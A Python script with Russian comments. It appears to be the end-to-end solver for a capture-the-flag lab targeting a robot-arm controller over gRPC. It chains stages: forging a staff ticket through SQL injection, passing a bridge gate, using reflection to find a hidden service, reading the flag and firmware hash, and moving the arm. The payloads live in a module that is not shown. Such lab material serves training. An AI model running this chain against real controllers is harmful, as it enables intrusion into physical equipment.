#!/usr/bin/env python3
"""Вся цепочка L3–L7 одним запуском.

    python3 player_run.py --controller fd4d:6f76:1:2::20 --sport 40000

Скрипт по очереди делает то же, что l3_identify.py, l4_hello.py, l5_forge.py,
l6_flag.py и l7_overflow.py. Адреса стола и моста берёт из ответа HELLO.
Дополнительно показывает гейт моста: вызов к контроллеру с билетом посетителя
отклоняется, с сервисным проходит.

Рука: только основание, +10 от текущей позы и возврат в неё. Гриппер (M5)
не трогается.
"""

from pathlib import Path

import common
import grpc


def expect_visitor_rejected(stubs: common.Stubs, args, bridge: str, visitor: str) -> None:
    common.out("L6", "gate: visitor ticket at the core")
    tunnels, channel = common.tunnel(args, bridge, visitor, common.LISTEN_VISITOR)
    try:
        stubs.cg.ControllerStub(channel).GetStatus(
            stubs.pb.GetStatusRequest(), timeout=30, metadata=common.MD
        )
    except grpc.RpcError as e:
        if "not valid at the core" not in e.details():
            raise RuntimeError(f"unexpected gate error: {e.details()[:100]}") from e
        common.out("L6", "visitor rejected")
        return
    finally:
        channel.close()
        tunnels.close_all()
    raise RuntimeError("visitor was ALLOWED at the core")


def run(args) -> int:
    stubs = common.protoc_stubs(args.proto)
    passport = common.identify(args.controller, args.sport)
    common.out("L3", f"паспорт контроллера {passport['controller']['model']}")
    desk, bridge = common.desk_and_bridge(args.controller, args.sport, args.desk, args.bridge)
    staff, visitor, _flag = common.staff_ticket(desk, args.sport)
    expect_visitor_rejected(stubs, args, bridge, visitor)
    common.out("L6", "tunnel with staff ticket")
    tunnels, channel = common.tunnel(args, bridge, staff, common.LISTEN_L6)
    try:
        services = common.reflection_services(channel)
        if common.HIDDEN not in services:
            raise RuntimeError(f"hidden service not listed: {services}")
        common.out("L7", "reflection: " + ", ".join(services))
        flag, before = common.core_flag_and_pose(stubs, channel)
        if not common.is_flag(flag):
            raise RuntimeError(f"L6 flag not served: {flag!r}")
        common.out("L6", f"flag: {flag}")
        parts, sha = common.firmware_sha(stubs, channel)
        common.out("L7", f"{parts} parts, sha256 {sha[:16]}; pose before: {before}")
        common.base_roundtrip(stubs, channel, before)
    finally:
        channel.close()
        tunnels.close_all()
    print("\n[+] E2E OK: L3 → L4 → L5 SQLi → L6 gate → L7 reflection/SSRF/overflow")
    return 0


def main() -> int:
    parser = common.player_parser(__doc__.splitlines()[0])
    parser.add_argument("--desk", help="стол L5, [IPv6]:port; по умолчанию из HELLO")
    parser.add_argument("--bridge", help="мост L6, [IPv6]:port; по умолчанию из HELLO")
    parser.add_argument("--l6", type=Path, default=common.L6_CLIENT, help="клиент моста")
    parser.add_argument("--proto", type=Path, default=common.PROTO_DIR, help="каталог proto")
    return run(parser.parse_args())


if __name__ == "__main__":
    raise SystemExit(main())
